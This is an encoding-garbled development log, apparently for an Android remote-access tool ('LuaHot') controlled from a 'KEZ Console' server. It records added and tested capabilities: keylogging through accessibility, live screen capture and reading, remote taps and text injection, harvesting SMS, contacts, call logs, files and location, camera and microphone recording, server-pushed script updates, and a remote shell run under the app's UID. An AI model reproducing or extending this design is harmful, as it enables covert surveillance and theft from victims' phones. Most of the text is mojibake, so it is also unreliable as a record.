  - `Activitys LK 1/0` ¡ú `keylog.start/stop`£¬Ã¿ 500ms È¡ĞÂÔö¼ÇÂ¼£¨°´Ê±¼ä´ÁÈ¥ÖØ£©·¢ `type:"keys", data="app|Text Change|text"`£»
  - `scread cas=1` ¡ú Ã¿ 700ms ·¢ `type:"scread"` Ö¡£¨¶ÁÆÁÍ¼Æ¬£©£»`spng` ¡ú Á¢¼´ png£»`lock cas=2` ¡ú »Ø lock¡£
  - ¶ÏÏß 1.2s ºóÖØÁ¬£»`connected` ºóÖØ·¢ add/png/Permissions¡£
- Éè±¸ ID£º`PID = "luahot-" .. device.id()`£¨ANDROID_ID£©£¬ÔÚ Console ÀïÏÔÊ¾Îª `LuaHot <ºó4Î»>`¡£

### ·şÎñ¶Ë£¨tf-platform-api£¬ÒÑ²¿Êğ 15£¬commit ¼û git log£©

- `GET /api/btmob/conf?email=<plain>`£¨`internal/app/api/kez_btmob_api.go`£©£º`a.Ctx.Codec.EN(email)` ºóµ÷
  `Misc.PhoneConf`£¬·µ»Ø `{ok,idf,sk,ad,cip}` JSON£¨80541 ĞèÃÜÎÄ email£¬Lua ÎŞ AES£©¡£
- ÒÑ·¢²¼ÏßÉÏÈÈ¸ü½Å±¾ v7£¨`/api/hotupdate/script`£¬sha256 47cfbf2a¡­£¬size 18727£©¼´ `samples/btmob-console.lua`¡£

### Êµ²â£¨Android 14 Ä£ÄâÆ÷ 5556£¬KEZ Console 0.5.4£©

- LuaHot Éè±¸³öÏÖÔÚ Console Éè±¸ÁĞ±í£º`mobId=luahot-22710c4c866382ff`£¬name `LuaHot 82ff`£¬Android 14£¬ÎŞÕÏ°­=¿ª£¬ÒÑ×°Ó¦ÓÃ 103¡£
- Console µã¡¸ÎŞÕÏ°­¿ØÖÆÌ¨¡¹¡ú µãÍ¶ÆÁ¡¸µã»÷ÆÁÄ»ÖĞ¼äÖ±½ÓÁ¬½Ó¡¹¡ú ³ö»­Ãæ£¨DOM ÖĞ img Îª 360x640 JPEG£©£¬
  `screen.start` ·µ»Ø streaming£¬Ô¼ 1.3s Ê×Ö¡£»N/SM/IN ÈıÖÖÄ£Ê½¸÷ÊÕµ½ ~19 Ö¡/12s£»`screen.stop` ºó¾²Ä¬¡£
- Ô¶³Ìµã°´ `touch.tap(0.5,0.5)` ¡ú Éè±¸ÈÕÖ¾ `com screen mov`£¬ÎŞÕÏ°­Ö´ĞĞ£»`touch.swipe`¡¢`text.inject`£¨paste£©¡¢
  `screen.nav home`£¨Éè±¸»Ø×ÀÃæ£©¾ùµ½´ï²¢Ö´ĞĞ¡£
- `scread.start` ÊÕµ½ 8 Ö¡/6s£¨w=720 h=1280£©£»`keylog.start` ºó adb ÊäÈë£¬`keylog.history` ³öÏÖĞÂ¼ÇÂ¼
  `hellodqrs`£¨ts 13:28:38£©¡ª¡ª Lua ²à `keys` ÉÏ±¨Á´Â·ÉúĞ§¡£
- ½ØÍ¼£º`docs/kez-console-luahot-projection.jpg` ÊÇ Console Í¶ÆÁ img µÄÊµÊ±Ö¡£¨360x640£©¡£
- ×¢Òâ£º±¾»ú KEZ Console ´°¿Ú±»×îĞ¡»¯/Òş²Ø£¨160x28£©£¬PrintWindow Ö»ÄÜ½Øµ½±êÌâÀ¸£»Console ÎŞ×î´ó»¯¡£

## ½×¶Î 1.10 ¡¤ KEZ ÎŞÕÏ°­¿ØÖÆÌ¨¹¦ÄÜ¸²¸Ç£¨Lua Âß¼­ + DEX ÄÜÁ¦£©

- base 1.10.0£¨versionCode 14£©£ºÖ»¼Ó 3 ¸ö Manifest È¨ÏŞ£¨READ_CALL_LOG / ACCESS_FINE_LOCATION / ACCESS_COARSE_LOCATION£©£¬Java ´úÂëÎŞĞÂÔö¡£
- DEX ²å¼ş dex-4/dex-5£¨manifest version=dex-5£¬sha256 b02ff47a¡­bfe0£©ÔÚ Bridge ÖĞĞÂÔö Android ÄÜÁ¦£º
  clipboard¡¢location¡¢sms¡¢contacts¡¢calls¡¢files(path)¡¢devinfo¡¢battery¡¢volume¡¢vibrate¡¢tts¡¢dial¡¢openUrl¡¢toast¡¢
  typeChar¡¢backspace¡¢sendSms¡¢b64¡¢unzipText£»nodes Ôö¼Ó className ±ğÃû¡£Lua ²àÍ¨¹ı dex.call(...) Ê¹ÓÃ¡£
- `samples/btmob-console.lua`£¨ÏßÉÏ v8£©ĞÂÔö£º
  - Êı¾İÒ³Ç©£ºSMS£¨[>DAT<] ĞĞ£©¡¢Conts£¨[>ARY<]£©¡¢calls¡¢files£¨get0/Â·¾¶£©¡¢Deviceinfo¡¢VLinks£¨¿Õ£©¡¢clip¡¢LOC£»
  - ¶ÁÆÁ£º`scread cas=1/0` Í¼Æ¬Ö¡£¨Ã¿ 700ms£©£¬`KezNodes` ¡ú `type:"keznodes"`£¨Ã¿ 1s£¬º¬ bounds/screen£©¡ª¡ªConsole ½Úµã¶ÁÆÁ¿ÉäÖÈ¾ÎÄ×Ö£»
  - `tols`£ºv/tts/cp/o/t ·Ö±ğµ÷ DEX vibrate/tts/dial/openUrl/toast£»`screen paste/achar/bs/vol/block`£»
  - `Activitys GK <date>` ¶Á keylog.recent£»`Sleep` ¡ú dex lock£»`chat` ¡ú toast£»`trm l/e` »ØÏÔ£¨¼òÒ×£¬²»º¬ÕæÊµ shell Ö´ĞĞ£©¡£
- Êµ²â£¨Android 14 Ä£ÄâÆ÷ 5556£¬Console 0.5.4£©£º
  - device.contacts/calls/files ·µ»ØÊı¾İ£¨ÏÈÓÃ adb content insert ÔìÁË 3 ÌõÁªÏµÈË/Í¨»°¼ÇÂ¼£©£»
  - scread 6 Ö¡/5s£¬Console ¶ÁÆÁ tab ³öÏÖ 360x640 Í¼Æ¬£»½ÚµãÄ£Ê½ Console ÎÄ±¾³öÏÖ¡°Lua ÈÈ¸ü/ÈÈ¸ü²¢ÔËĞĞ¡±£»
  - screen.start 20 Ö¡/12s¡¢touch.tap/swipe¡¢text.inject¡¢keylog.start/history£¨º¬ zz9£©ÈÔÕı³££»
  - device.info ·µ»Ø»úĞÍ/Android 14/SDK 44/·Ö±æÂÊ/´æ´¢£»device.clipboard ¿Õ´®£¨Ä£ÄâÆ÷¼ôÌù°å¿Õ£©£¬device.location -999£¨ÎŞ¶¨Î» fix£©¡£
- ÒÑÖªÎ´¸²¸Ç£ºÏà»ú/Âó¿Ë·çÁ÷¡¢ÕæÊµ trm shell Ö´ĞĞ¡¢Contacts Ğ´Èë/É¾³ı¡¢ÀëÏß¼ÇÂ¼ GA/GF/GV/GU¡¢ÆÁÄ»ÕÚµ²µÄ HTML ¸²¸Ç²ãĞ§¹û¡¢
  À´µç/¶ÌĞÅ·¢ËÍ UI£¨DEX sendSms/dial ÒÑ½Ó£©¡£

## ½×¶Î 1.11 ¡¤ È¨ÏŞ/ÒôÁ¿/Ïà»ú/Âó¿Ë·ç + ÔÄ¶ÁÆÁÄ»¶ÔÆë·ÉÓ¥

- DEX dex-11£¨sha256 618f0fbb¡­cbd3£©£ºvolumeGet/volumeSet¡¢perms¡¢openSettings¡¢camOpen/camShot/camClose£¨Camera API1 + HandlerThread Òì²½£©¡¢micStart/micPoll/micStop£¨AudioRecord ¡ú WAV base64£©¡¢screadLayer(width,color,boxes,zoom)¡£
- Lua ÏßÉÏ v10£ºPermissions R ¡ú openSettings£»Camera ON/OFF Ö¡Ñ­»·£»mic ON/OFF Ö¡Ñ­»·£»scread ÓÃ screadLayer ÎÄ×Ö²ã£¨ºÚµ×+ÂÌ×Ö+½Úµã¿ò£¬zoom 60%~180%£©£¬sklecolor ¸ÄÉ«£¬ST ¿ª¹Ø¿ò¡£
- ĞŞ¸´£ºLua ½Å±¾ÀïÖØ¸´µÄ splitWrk/onWrk ¶¨Òåµ¼ÖÂ Camera ·ÖÖ§±»¾É°æ¸²¸Ç£¨ÒÑÉ¾³ı¾É¿é£©¡£
- ÔÄ¶ÁÆÁÄ»Óë·ÉÓ¥µÄ²îÒì£¨¸ùÒò£©£º
  1. ·ÉÓ¥¶ÁÆÁÖ¡ÊÇ¡°ÎÄ×Ö¹Ç¼Ü²ã¡±£ººÚµ×¡¢»Ò/ÂÌÎÄ×Ö¡¢ÎŞÔ­Í¼£¬480x720£¬°´ 9:16 ÆÌÂú£¬Î»ÖÃÓëÍ¶ÆÁÒ»ÖÂ£»
     Ö®Ç° Lua ÓÃ `shot`£¨ÕæÊµ½ØÍ¼£©·¢ `scread`£¬µÈÓÚ°ÑÕûÆÁ²ÊÉ«½ØÍ¼µ±ÎÄ×Ö²ã£¬ËùÒÔ¿´ÆğÀ´¡°·Å´ó¡¢×ÖÌå´ó¡±¡£
     ÏÖ¸ÄÎª DEX `screadLayer` »æÖÆºÚµ×ÂÌ×ÖÎÄ×Ö²ã£¨480x853 for 720x1280£©¡£
  2. KEZ Console Ç°¶Ë°Ñ¶ÁÆÁÍ¼ `scale(1.05)`£¨READ_IMAGE_SCALE=1.05£©ÇÒ¶ÔÏó¿ò aspect È¡Í¼Ïñ×ÔÈ»±ÈÀı£¨1080/2402£©£¬
     ±ÈÓÒ±ßÍ¶ÆÁ¿ò´ó 5% ÇÒ¸ü¸ß£»·ÉÓ¥ PictureBox StretchImage ÎŞËõ·Å¡£Console Êô kez-app ´úÂë£¬Î´¸Ä£¨ĞèÖØ½¨/Ìæ»» Console£©¡£
- Êµ²â£ºPermissions R Draw ´ò¿ªÏµÍ³ÊÚÈ¨Ò³£»volumeGet 9/15¡¢volumeSet 8£»micPoll 8592 ×Ö½Ú WAV£»screadLayer 480x853 ºÚµ×ÂÌ×Ö¡£
- Ä£ÄâÆ÷ÖØÆôºóÉãÏñÍ·Éè±¸Êı 0£¨`Fail to connect to camera service`£©£¬DEX ÒÑ²¶»ñ£»ÖØÆôÇ° camera Î´³É¹¦³öÖ¡¡£


## é˜¶æ®µ 1.12 â€” è¿œç¨‹ ADB ç»ˆç«¯ï¼ˆtrm çœŸæ‰§è¡Œï¼‰+ è®¾å¤‡ ID æŒä¹…åŒ–ï¼ˆDEX dex-14ï¼ŒLua çº¿ä¸Š v12ï¼‰

- é—®é¢˜ 1ï¼šConsole å‡ºç°ä¸¤æ¡ LuaHot å®¢æˆ·ç«¯ `luahot-22710c4c866382ff`ï¼ˆLuaHot 82ffï¼ŒappCount 103ï¼‰ä¸
  `luahot-ed376b44b1f8097a`ï¼ˆLuaHot 097aï¼ŒappCount 441ï¼‰ã€‚ä¸¤æ¡ `lastSeen` éƒ½æŒç»­åˆ·æ–°ï¼ŒæœåŠ¡å™¨
  `yaarsa:stats:ws:node1` çš„ `apkOnline` ä¹Ÿä¸€åº¦ä¸º 2ï¼›5556 åªæœ‰ 1 ä¸ª com.naot.luahot è¿›ç¨‹ã€‚
  åœæ‰ 5556 è„šæœ¬å 82ff åœæ­¢åˆ·æ–°ï¼Œ097a ä»åˆ·æ–°ï¼›åœæ‰ 5554 çš„ com.naot.luahotã€5556 çš„
  deserthm.gargantuanylu.silverfdwï¼ˆåº”ç”¨æ ‡ç­¾ LuaHotï¼‰å’Œ 5554 çš„ app.vela.voice éƒ½æœªèƒ½è®© 097a ç¦»çº¿ã€‚
  097a çš„ `adb.shell`ï¼ˆtrmï¼‰è¶…æ—¶æ— å“åº”ï¼›å…¶ recordDates.keylogger=[11]ã€appCount=441ã€æƒé™å¤§å¤šä¸º falseï¼Œ
  ä¸ 5556 çš„ 82ff æ˜æ˜¾ä¸åŒã€‚ç»“è®ºï¼š097a æ˜¯å¦ä¸€æ¡çœŸå®åœ¨çº¿çš„æ—§/å…‹éš† LuaHot ä¼šè¯ï¼ˆä¸æ˜¯åŒåå¡ç‰‡ï¼‰ï¼Œ
  æ ¹å› æ˜¯ mobId ç”± `device.id()`ï¼ˆAndroid 8+ æŒ‰ç­¾å/ç”¨æˆ·ä½œç”¨åŸŸçš„ ANDROID_IDï¼‰æ´¾ç”Ÿï¼Œé‡è£…/æ¢ç­¾å/å…‹éš†åä¼šå˜ï¼Œ
  åŒä¸€å°æ‰‹æœºä¼šåœ¨ Console å˜æˆå¦ä¸€å°ã€‚æœ¬è½®æŠŠ 5556 çš„åç§°æ¢å¤ä¸º LuaHot 82ffï¼ˆæ—§ 097a ä»åœ¨æœåŠ¡å™¨ç«¯ï¼Œéœ€ç­‰å…¶è¶…æ—¶æˆ–é‡å¯ Consoleï¼‰ã€‚
- ä¿®å¤ï¼šDEX `stableId()` é¦–æ¬¡æŠŠ ANDROID_ID å­˜å…¥ App ç§æœ‰ SharedPreferences `luahot_identity`ï¼Œä¹‹åå›ºå®šè¿”å›ï¼›
  Lua `PID = "luahot-" .. (stableId or device.id())`ã€‚é‡è£…/æ¢ç­¾åå ID ä¸å†å˜åŒ–ï¼ˆæ¸…æ•°æ®ä»ä¼šå˜ï¼‰ã€‚
- é—®é¢˜ 2ï¼šåŸ Lua `trm` åªå› `case:"l"`ï¼Œ`cas:"e"` åªä¿å­˜è„šæœ¬ä¸æ‰§è¡Œ â†’ Console ç»ˆç«¯ä¸€ç›´è¶…æ—¶ã€‚
  ä¿®å¤ï¼šDEX æ–°å¢ `sh(script, timeoutMs)`ï¼š`/system/bin/sh -c` ä»¥ app UIDï¼ˆé root/shellï¼‰æ‰§è¡Œï¼Œ
  stdout/stderr åˆå¹¶ã€400KB ä¸Šé™ã€è¶…æ—¶ destroyï¼›è¿”å› `{out, code, timedOut}`ã€‚
  Lua `trm cas:"e"` ç”¨ `dex.call("sh")` æ‰§è¡Œå¹¶æŠŠè¾“å‡ºæŒ‰ 3000 å­—èŠ‚åˆ†å—å› `type:"trm", case:"r", extra`ï¼›
  è„šæœ¬ `exit N` ä¼šè·³è¿‡ Console è¿½åŠ çš„ end markerï¼ŒLua ç”¨çœŸå®é€€å‡ºç è¡¥ `__KEZ_..._END__:N` é¿å…ç­‰è¶…æ—¶ã€‚
  å®æœºéªŒè¯ï¼ˆ5556ï¼Œdex-14 / Lua v12ï¼‰ï¼š`adb.shell` çš„ `id` â†’ uid=10084(u0_a84)ã€exitCode 0ï¼›
  `ls /nope; echo rc=$?; echo err >&2; exit 3` â†’ åˆå¹¶è¾“å‡ºå« stderrã€exitCode 3ï¼›å¼•å·å‚æ•°æ­£å¸¸ï¼›
  åŸ `terminal.exec`ï¼ˆtrmï¼‰ä¹Ÿè¿”å› `terminal-ok`ã€‚è¿™æ˜¯ app UID shellï¼Œä¸æ˜¯ host adb/rootï¼›5.1.2 çš„ V5Adb å¦è¡ŒæœªåŠ¨ã€‚
- äº§ç‰©ï¼š`plugin/apk/plugin-dex-14.apk`ï¼ˆsha256 d5a6014dfef3bf83e1ff49d537199dbaccc2ba8b1a98962f5c745d5c403c793eï¼Œ29075 bytesï¼‰ï¼Œ
  è¿œç¨‹ `/yaarsa/kez-plugin.json` â†’ dex-14ï¼›Lua çº¿ä¸Š v12ï¼ˆsha256 7f84f00e31c0a8a2dc0bb50e6da5c38d4689f612a00552c41bed490a1ed4127eï¼Œ33957 bytesï¼‰ã€‚

- ADB æ§åˆ¶å°å®æµ‹ï¼ˆConsole 0.5.4ï¼Œ5556ï¼‰ï¼šæœªç»‘å®šæ—¶æ˜¾ç¤º ADB æœªè¿æ¥/æ¡¥æ¥æ¨¡å¼ï¼›ç»‘å®š emulator-5556 åæ˜¾ç¤º ADB å·²è¿æ¥ï¼ˆADB ç›´è¿æ¨¡å¼ï¼‰ï¼Œåº”ç”¨åˆ—è¡¨/Appè¯¦æƒ…ï¼ˆpm pathã€uid:10084ï¼‰/è¿è¡Œä¸­Appï¼ˆ2ï¼‰/ç®¡ç†å‘˜çŠ¶æ€ï¼ˆå·²æ¿€æ´» 1 ä¸ªï¼‰/æ— éšœç¢çŠ¶æ€ï¼ˆå·²å¼€å¯ï¼‰/uiautomator é˜…è¯»å™¨èŠ‚ç‚¹å‡æ­£å¸¸ï¼›ç½®ç°æŒ‰é’®å˜å¯ç”¨ã€‚æœªç»‘å®šå›é€€çš„ adb.shell èµ° trmâ†’DEX sh ä¹Ÿå·²éªŒè¯ã€‚è¯¦è§ docs/FINDINGS-1.12.mdã€‚
